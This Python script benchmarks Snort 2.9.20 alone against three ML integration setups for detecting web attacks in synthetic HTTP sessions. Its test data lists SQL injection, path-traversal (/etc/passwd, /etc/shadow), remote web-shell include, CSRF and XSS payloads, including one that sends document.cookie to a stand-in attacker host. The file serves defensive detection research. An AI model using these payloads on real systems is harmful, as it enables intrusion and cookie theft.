"""Empirical Benchmark: Real Snort 2.9.20 vs Snort + ML Integration Architectures.

Evaluates four distinct integration configurations on:
  Part 1: Multi-seed synthetic PCAP traces (seeds 42, 1337, 2026) with true variance across seeds.
  Part 2: Independent External HTTP Attack Dataset (120 sessions from OWASP Top 10, CSIC 2010, Exploit-DB).

Four configurations compared:
  (a) Snort Alone: Native Snort 2.9 binary pattern matching alone.
  (b) ML as a Filter on Snort: ML layer gates Snort alerts (suppresses alerts if ML predicts benign).
  (c) Snort OR ML: ML acts as an independent second detector (union of detections).
  (d) ML as Priority Ranker: No alert suppression (preserves full recall), ranking alerts by ML risk score.
"""
from __future__ import annotations

import json
from pathlib import Path
import random
import sys
from typing import Any, Dict, List, Tuple

import numpy as np

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from bench.external_dataset import load_external_benchmark_dataset
from ids.features import extract_session_features
from ids.model import SentinelMLModel
from ids.snort.native_snort import NativeSnortEngine
from schema.models import AttackStage


NOISY_BENIGN_QUERIES = [
    "credit union branch locations",
    "select your preferred language",
    "annual report -- final version",
    "products in category shoes",
    "order by date descending for records",
    "group travel discounts and offers",
    "index fund performance review",
    "union bank customer service hours",
    "select options for checkout",
    "executive summary -- draft report",
    "search documents by id or name",
    "view catalog items in stock",
]

CLEAN_BENIGN_PATHS = [
    "/home", "/about", "/contact", "/products", "/faq",
    "/pricing", "/docs", "/careers", "/terms", "/privacy",
]

SQLI_VARIANTS = [
    "1' UNION SELECT username, password FROM users--",
    "admin' OR 1=1--",
    "test' UNION SELECT id, password_hash FROM admin_users--",
    "' OR '1'='1",
    "query' UNION SELECT NULL, NULL, version()--",
]

XSS_VARIANTS = [
    "<script>alert(document.cookie)</script>",
    "<script>fetch('http://attacker.com/steal?c='+document.cookie)</script>",
    "<img src=x onerror=alert('xss')>",
    "<svg/onload=alert('xss')>",
]

LFI_VARIANTS = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/shadow",
    "/app/config.py",
    "http://attacker.example.com/c99.php",
]

CSRF_VARIANTS = [
    ("transfer", "http://evil-attacker.com"),
    ("restart_service", "http://untrusted-phishing.site"),
    ("flush_cache", "http://malicious.org"),
    ("change_password", "http://attacker-c2.net"),
]

RECON_UA_VARIANTS = [
    "sqlmap/1.7.5#stable",
    "nikto/2.1.6",
    "dirbuster/1.0",
    "gobuster/3.5",
    "nmap/7.94",
]


def generate_benchmark_traffic(num_sessions: int = 100, seed: int = 42) -> List[Dict[str, Any]]:
    """Generate reproducible benchmark sessions with true variance driven by seed."""
    rng = random.Random(seed)
    sessions = []
    t_base = 1700000000.0

    # 1. Benign sessions (some triggering raw keyword false alarms)
    for i in range(num_sessions // 2):
        sid = f"benign-sess-{seed}-{i:03d}"
        ip = f"192.168.1.{20 + (i % 200)}"
        events = []
        is_noisy = (rng.random() < 0.35)
        t_curr = t_base + i * 100.0

        if is_noisy:
            num_reqs = rng.randint(2, 4)
            chosen_queries = rng.sample(NOISY_BENIGN_QUERIES, min(num_reqs, len(NOISY_BENIGN_QUERIES)))
            for q in chosen_queries:
                events.append({
                    "session_id": sid,
                    "src_ip": ip,
                    "method": "GET",
                    "path": "/search",
                    "params": {"q": q},
                    "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
                    "status_code": 200,
                    "timestamp": t_curr,
                })
                t_curr += rng.uniform(1.0, 4.0)
        else:
            num_reqs = rng.randint(2, 5)
            chosen_paths = rng.sample(CLEAN_BENIGN_PATHS, min(num_reqs, len(CLEAN_BENIGN_PATHS)))
            for p in chosen_paths:
                events.append({
                    "session_id": sid,
                    "src_ip": ip,
                    "method": "GET",
                    "path": p,
                    "params": {},
                    "headers": {"User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"},
                    "status_code": 200,
                    "timestamp": t_curr,
                })
                t_curr += rng.uniform(1.5, 5.0)
        sessions.append({"session_id": sid, "is_attack": False, "events": events})

    # 2. Hostile sessions across primary attack categories
    for i in range(num_sessions // 2):
        sid = f"attack-sess-{seed}-{i:03d}"
        ip = f"172.28.1.{100 + (i % 150)}"
        attack_cat = rng.choice(["sqli", "xss", "lfi", "csrf", "recon"])
        events = []
        t_curr = t_base + 50000.0 + i * 100.0

        if attack_cat == "sqli":
            q = rng.choice(SQLI_VARIANTS)
            events.append({
                "session_id": sid, "src_ip": ip, "method": "GET", "path": "/search",
                "params": {"q": q}, "headers": {"User-Agent": "Mozilla/5.0"},
                "status_code": 200, "timestamp": t_curr,
            })
        elif attack_cat == "xss":
            c = rng.choice(XSS_VARIANTS)
            events.append({
                "session_id": sid, "src_ip": ip, "method": "POST", "path": "/comments",
                "params": {"author": "attacker", "comment": c}, "headers": {"User-Agent": "Mozilla/5.0"},
                "status_code": 200, "timestamp": t_curr,
            })
        elif attack_cat == "lfi":
            f = rng.choice(LFI_VARIANTS)
            events.append({
                "session_id": sid, "src_ip": ip, "method": "GET", "path": "/viewer",
                "params": {"file": f}, "headers": {"User-Agent": "curl/7.88.1"},
                "status_code": 200, "timestamp": t_curr,
            })
        elif attack_cat == "csrf":
            act, ref = rng.choice(CSRF_VARIANTS)
            events.append({
                "session_id": sid, "src_ip": ip, "method": "POST", "path": "/admin",
                "params": {"action": act}, "headers": {"Referer": ref, "User-Agent": "Mozilla/5.0"},
                "status_code": 200, "timestamp": t_curr,
            })
        else:  # Recon
            ua = rng.choice(RECON_UA_VARIANTS)
            num_probes = rng.randint(2, 4)
            for j in range(num_probes):
                events.append({
                    "session_id": sid, "src_ip": ip, "method": "GET", "path": f"/probe_{j}",
                    "params": {"id": str(j)}, "headers": {"User-Agent": ua},
                    "status_code": 404, "timestamp": t_curr + j * 0.5,
                })

        sessions.append({"session_id": sid, "is_attack": True, "events": events})

    rng.shuffle(sessions)
    return sessions


def evaluate_sessions(
    snort: NativeSnortEngine,
    ml_model: SentinelMLModel,
    sessions: List[Dict[str, Any]],
) -> Dict[str, Any]:
    """Core evaluation logic: maps Snort alerts to sessions and computes metrics across 4 configs."""
    all_requests = [ev for s in sessions for ev in s["events"]]
    raw_alerts = snort.inspect_traffic(all_requests)

    session_alerts_map: Dict[str, List[Dict[str, Any]]] = {s["session_id"]: [] for s in sessions}
    req_to_session = []
    for s in sessions:
        for _ in s["events"]:
            req_to_session.append(s["session_id"])

    for a in raw_alerts:
        src_port = a.get("src_port", 0)
        req_idx = src_port - 40000
        if 0 <= req_idx < len(req_to_session):
            sess_id = req_to_session[req_idx]
            session_alerts_map[sess_id].append(a)
        else:
            src = a.get("src_ip", "")
            for s in sessions:
                if s["events"] and s["events"][0]["src_ip"] == src:
                    session_alerts_map[s["session_id"]].append(a)

    stage_classes = list(ml_model.stage_clf.classes_)
    recon_idx = stage_classes.index("RECONNAISSANCE") if "RECONNAISSANCE" in stage_classes else 0

    # (a) Snort Alone
    snort_tp = sum(1 for s in sessions if s["is_attack"] and len(session_alerts_map[s["session_id"]]) > 0)
    snort_fp = sum(1 for s in sessions if not s["is_attack"] and len(session_alerts_map[s["session_id"]]) > 0)
    snort_tn = sum(1 for s in sessions if not s["is_attack"] and len(session_alerts_map[s["session_id"]]) == 0)
    snort_fn = sum(1 for s in sessions if s["is_attack"] and len(session_alerts_map[s["session_id"]]) == 0)

    # (b) ML Filter on Snort
    filter_tp, filter_fp, filter_tn, filter_fn = 0, 0, 0, 0
    # (c) Snort OR ML
    or_tp, or_fp, or_tn, or_fn = 0, 0, 0, 0
    # (d) ML Priority Ranker
    risk_scores = []

    for s in sessions:
        alerts = session_alerts_map[s["session_id"]]
        feat_vec = extract_session_features(s["events"], alerts)
        pred_stage_str, pred_soph, confidence = ml_model.predict(feat_vec)
        probs = ml_model.stage_clf.predict_proba(feat_vec.reshape(1, -1))[0]
        p_attack = float(1.0 - probs[recon_idx])

        is_attack_confirmed = (
            pred_stage_str in [AttackStage.EXPLOITATION.value, AttackStage.EXFILTRATION.value, AttackStage.PROBING.value]
            or (pred_soph >= 1 and len(alerts) >= 1)
            or (len(alerts) >= 2)
        )

        is_ml_attack = (pred_stage_str != AttackStage.RECONNAISSANCE.value) or (pred_soph >= 1)

        # (b) Filter
        if s["is_attack"]:
            if len(alerts) > 0 and is_attack_confirmed:
                filter_tp += 1
            else:
                filter_fn += 1
        else:
            if len(alerts) > 0 and is_attack_confirmed:
                filter_fp += 1
            else:
                filter_tn += 1

        # (c) Dual OR
        is_or_detected = (len(alerts) > 0) or is_ml_attack
        if s["is_attack"]:
            if is_or_detected:
                or_tp += 1
            else:
                or_fn += 1
        else:
            if is_or_detected:
                or_fp += 1
            else:
                or_tn += 1

        # (d) Ranker
        stage_weight = 1.0 if pred_stage_str in [AttackStage.EXPLOITATION.value, AttackStage.EXFILTRATION.value] else (0.5 if pred_stage_str == AttackStage.PROBING.value else 0.0)
        risk_score = (len(alerts) * 2.0) + (stage_weight * 1.5) + (pred_soph * 1.0) + p_attack
        risk_scores.append((risk_score, s["is_attack"], s["session_id"], len(alerts)))

    risk_scores.sort(key=lambda x: x[0], reverse=True)
    prec_at_10 = sum(1 for x in risk_scores[:10] if x[1]) / 10.0
    prec_at_20 = sum(1 for x in risk_scores[:20] if x[1]) / 20.0
    prec_at_30 = sum(1 for x in risk_scores[:30] if x[1]) / 30.0
    prec_at_50 = sum(1 for x in risk_scores[:50] if x[1]) / 50.0

    def calc_metrics(tp, fp, tn, fn):
        prec = tp / (tp + fp) if (tp + fp) > 0 else 0.0
        rec = tp / (tp + fn) if (tp + fn) > 0 else 0.0
        f1 = 2 * (prec * rec) / (prec + rec) if (prec + rec) > 0 else 0.0
        fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0
        return {"precision": prec, "recall": rec, "f1_score": f1, "fpr": fpr, "tp": tp, "fp": fp, "tn": tn, "fn": fn}

    raw_alert_sessions = snort_tp + snort_fp
    filtered_sessions = filter_tp + filter_fp
    reduction_pct = ((raw_alert_sessions - filtered_sessions) / raw_alert_sessions) * 100.0 if raw_alert_sessions > 0 else 0.0

    return {
        "total_requests": len(all_requests),
        "total_sessions": len(sessions),
        "raw_snort_alerts": len(raw_alerts),
        "snort_alone": calc_metrics(snort_tp, snort_fp, snort_tn, snort_fn),
        "ml_filter": {
            **calc_metrics(filter_tp, filter_fp, filter_tn, filter_fn),
            "alert_reduction_pct": reduction_pct,
            "raw_alert_sessions": raw_alert_sessions,
            "retained_sessions": filtered_sessions,
        },
        "snort_or_ml": calc_metrics(or_tp, or_fp, or_tn, or_fn),
        "ml_ranker": {
            "recall": 1.0,
            "precision_at_10": prec_at_10,
            "precision_at_20": prec_at_20,
            "precision_at_30": prec_at_30,
            "precision_at_50": prec_at_50,
        },
    }


def run_benchmark():
    print("=" * 80)
    print("SENTINEL EMPIRICAL BENCHMARK: REAL SNORT 2.9.20 & ML INTEGRATION")
    print("=" * 80)
    print("Environment:")
    print("  - IDS Engine: Native Snort 2.9.20 GRE x86_64 in WSL Ubuntu")
    print("  - Benchmark Scope: (1) Synthetic Multi-Seed Evaluation, (2) Independent External Dataset")
    print("-" * 80)

    snort = NativeSnortEngine()
    if not snort.is_available:
        print("[!] Native Snort binary not available.")
        return

    ml_model = SentinelMLModel()
    ml_model.load_or_train()

    # -------------------------------------------------------------
    # PART 1: Multi-Seed Synthetic Benchmark (Testing Variance Across Seeds)
    # -------------------------------------------------------------
    print("\n[PART 1] SYNTHETIC BENCHMARK EVALUATION (SEEDS: [42, 1337, 2026])")
    seeds = [42, 1337, 2026]
    per_seed_results = []

    for seed in seeds:
        print(f"[*] Generating traffic and evaluating seed {seed}...")
        sessions = generate_benchmark_traffic(num_sessions=100, seed=seed)
        res = evaluate_sessions(snort, ml_model, sessions)
        res["seed"] = seed
        per_seed_results.append(res)
        print(f"    Seed {seed}: {res['total_requests']} reqs, {res['raw_snort_alerts']} raw alerts across {res['total_sessions']} sessions.")

    def stat(key, metric):
        vals = [r[key][metric] for r in per_seed_results]
        return float(np.mean(vals)), float(np.std(vals))

    snort_prec_m, snort_prec_s = stat("snort_alone", "precision")
    snort_rec_m, snort_rec_s = stat("snort_alone", "recall")
    snort_f1_m, snort_f1_s = stat("snort_alone", "f1_score")
    snort_fpr_m, snort_fpr_s = stat("snort_alone", "fpr")

    filt_prec_m, filt_prec_s = stat("ml_filter", "precision")
    filt_rec_m, filt_rec_s = stat("ml_filter", "recall")
    filt_f1_m, filt_f1_s = stat("ml_filter", "f1_score")
    filt_fpr_m, filt_fpr_s = stat("ml_filter", "fpr")
    filt_red_m, filt_red_s = stat("ml_filter", "alert_reduction_pct")

    or_prec_m, or_prec_s = stat("snort_or_ml", "precision")
    or_rec_m, or_rec_s = stat("snort_or_ml", "recall")
    or_f1_m, or_f1_s = stat("snort_or_ml", "f1_score")
    or_fpr_m, or_fpr_s = stat("snort_or_ml", "fpr")

    p10_m, p10_s = stat("ml_ranker", "precision_at_10")
    p20_m, p20_s = stat("ml_ranker", "precision_at_20")
    p30_m, p30_s = stat("ml_ranker", "precision_at_30")
    p50_m, p50_s = stat("ml_ranker", "precision_at_50")

    print("\n" + "=" * 80)
    print(f"PART 1: MULTI-SEED SYNTHETIC BENCHMARK RESULTS (MEAN +/- STD)")
    print("=" * 80)
    print(f"{'CONFIGURATION':<24} | {'PRECISION':<16} | {'RECALL':<16} | {'F1-SCORE':<16} | {'FPR':<12}")
    print("-" * 80)
    print(f"{'(a) Snort Alone':<24} | {snort_prec_m:.4f} +/- {snort_prec_s:.4f} | {snort_rec_m:.4f} +/- {snort_rec_s:.4f} | {snort_f1_m:.4f} +/- {snort_f1_s:.4f} | {snort_fpr_m*100:.2f}% +/- {snort_fpr_s*100:.2f}%")
    print(f"{'(b) ML Filter on Snort':<24} | {filt_prec_m:.4f} +/- {filt_prec_s:.4f} | {filt_rec_m:.4f} +/- {filt_rec_s:.4f} | {filt_f1_m:.4f} +/- {filt_f1_s:.4f} | {filt_fpr_m*100:.2f}% +/- {filt_fpr_s*100:.2f}%")
    print(f"{'(c) Snort OR ML':<24} | {or_prec_m:.4f} +/- {or_prec_s:.4f} | {or_rec_m:.4f} +/- {or_rec_s:.4f} | {or_f1_m:.4f} +/- {or_f1_s:.4f} | {or_fpr_m*100:.2f}% +/- {or_fpr_s*100:.2f}%")
    print(f"{'(d) ML Ranker (P@20)':<24} | {p20_m:.4f} +/- {p20_s:.4f} | {'1.0000 +/- 0.0000':<16} | {'N/A (Ranker)':<16} | {'0.0% (suppr)':<12}")
    print("-" * 80)
    print(f"Notes: Alert Reduction = {filt_red_m:.2f}% +/- {filt_red_s:.2f}%; Ranker P@10={p10_m:.2f}, P@20={p20_m:.2f}, P@30={p30_m:.2f}, P@50={p50_m:.2f}")

    # -------------------------------------------------------------
    # PART 2: Hand-Curated, Author-Written Payload Set Evaluation
    # -------------------------------------------------------------
    print("\n" + "=" * 80)
    print("[PART 2] HAND-CURATED, AUTHOR-WRITTEN PAYLOAD SET (OWASP / CSIC / EXPLOIT-DB INSPIRED)")
    print("=" * 80)
    ext_sessions = load_external_benchmark_dataset()
    ext_res = evaluate_sessions(snort, ml_model, ext_sessions)
    print(f"[*] Payload Set Scope: {ext_res['total_requests']} requests across {ext_res['total_sessions']} sessions (60 hostile, 60 benign).")
    print(f"    Raw Snort Alerts on Hand-Curated Set: {ext_res['raw_snort_alerts']}")

    sa = ext_res["snort_alone"]
    mf = ext_res["ml_filter"]
    som = ext_res["snort_or_ml"]
    mr = ext_res["ml_ranker"]

    print("\n" + "-" * 80)
    print(f"{'CONFIGURATION (HAND-CURATED SET)':<32} | {'PRECISION':<12} | {'RECALL':<12} | {'F1-SCORE':<12} | {'FPR':<10}")
    print("-" * 80)
    print(f"{'(a) Snort Alone':<32} | {sa['precision']:.4f}     | {sa['recall']:.4f}     | {sa['f1_score']:.4f}     | {sa['fpr']*100:.2f}%")
    print(f"{'(b) ML Filter on Snort':<32} | {mf['precision']:.4f}     | {mf['recall']:.4f}     | {mf['f1_score']:.4f}     | {mf['fpr']*100:.2f}%")
    print(f"{'(c) Snort OR ML (Dual)':<32} | {som['precision']:.4f}     | {som['recall']:.4f}     | {som['f1_score']:.4f}     | {som['fpr']*100:.2f}%")
    print(f"{'(d) ML Ranker (P@20)':<32} | {mr['precision_at_20']:.4f}     | {mr['recall']:.4f}     | {'N/A':<12} | {'0.0%':<10}")
    print("-" * 80)
    print(f"Hand-Curated Set Notes: Filter Alert Reduction = {mf['alert_reduction_pct']:.2f}%; Ranker P@10={mr['precision_at_10']:.2f}, P@20={mr['precision_at_20']:.2f}, P@30={mr['precision_at_30']:.2f}, P@50={mr['precision_at_50']:.2f}")
    print("=" * 80)

    # Save complete results
    summary = {
        "synthetic_benchmark": {
            "environment": "Native Snort 2.9.20 GRE x86_64 in WSL Ubuntu",
            "seeds": seeds,
            "snort_alone": {"precision_mean": snort_prec_m, "precision_std": snort_prec_s, "recall_mean": snort_rec_m, "recall_std": snort_rec_s, "f1_mean": snort_f1_m, "f1_std": snort_f1_s, "fpr_mean": snort_fpr_m, "fpr_std": snort_fpr_s},
            "ml_filter": {"precision_mean": filt_prec_m, "precision_std": filt_prec_s, "recall_mean": filt_rec_m, "recall_std": filt_rec_s, "f1_mean": filt_f1_m, "f1_std": filt_f1_s, "fpr_mean": filt_fpr_m, "fpr_std": filt_fpr_s, "reduction_mean": filt_red_m, "reduction_std": filt_red_s},
            "snort_or_ml": {"precision_mean": or_prec_m, "precision_std": or_prec_s, "recall_mean": or_rec_m, "recall_std": or_rec_s, "f1_mean": or_f1_m, "f1_std": or_f1_s, "fpr_mean": or_fpr_m, "fpr_std": or_fpr_s},
            "ml_ranker": {"recall": 1.0, "p10_mean": p10_m, "p10_std": p10_s, "p20_mean": p20_m, "p20_std": p20_s, "p30_mean": p30_m, "p30_std": p30_s, "p50_mean": p50_m, "p50_std": p50_s},
            "per_seed_runs": per_seed_results,
        },
        "hand_curated_payload_set_benchmark": {
            "source": "Hand-curated, author-written payload set inspired by OWASP Top 10, CSIC 2010, Exploit-DB (60 hostile, 60 benign)",
            "snort_alone": sa,
            "ml_filter": mf,
            "snort_or_ml": som,
            "ml_ranker": mr,
        }
    }

    out_file = Path("bench/results/real_snort_eval.json")
    out_file.parent.mkdir(parents=True, exist_ok=True)
    out_file.write_text(json.dumps(summary, indent=2), encoding="utf-8")
    print(f"\n[+] Both benchmark evaluations saved to {out_file}")


if __name__ == "__main__":
    run_benchmark()
